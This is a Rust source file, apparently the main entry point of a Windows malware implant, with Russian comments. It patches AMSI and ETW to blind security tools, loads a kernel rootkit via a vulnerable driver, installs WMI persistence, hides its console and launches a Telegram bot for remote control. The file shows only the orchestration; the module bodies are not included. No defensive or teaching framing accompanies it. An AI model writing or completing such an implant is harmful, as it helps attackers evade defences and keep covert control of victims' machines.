mod syscalls;
mod etw;
mod persist;
mod telegram;
mod defense;
mod loader;

use std::thread;
use std::time::Duration;

fn main() {
    unsafe {
        // 1. Ослепляем защиту
        defense::patch_amsi_etw();
        
        // 2. Загружаем Ring 0 (требует уязвимого драйвера или тестового режима)
        loader::load_rootkit(); 
    }

    // 3. WMI Персистентность
    persist::setup_wmi_persistence();

    // 4. Скрываем консоль
    unsafe {
        use windows::Win32::System::Console::GetConsoleWindow;
        use windows::Win32::UI::WindowsAndMessaging::{ShowWindow, SW_HIDE};
        let hwnd = GetConsoleWindow();
        if hwnd.0 != 0 { ShowWindow(hwnd, SW_HIDE); }
    }

    // 5. Запускаем бота
    thread::spawn(|| {
        telegram::poll_bot();
    });

    // 6. Вечный цикл (чтобы процесс не завершился)
    loop {
        unsafe { defense::secure_sleep(60); }
    }
}
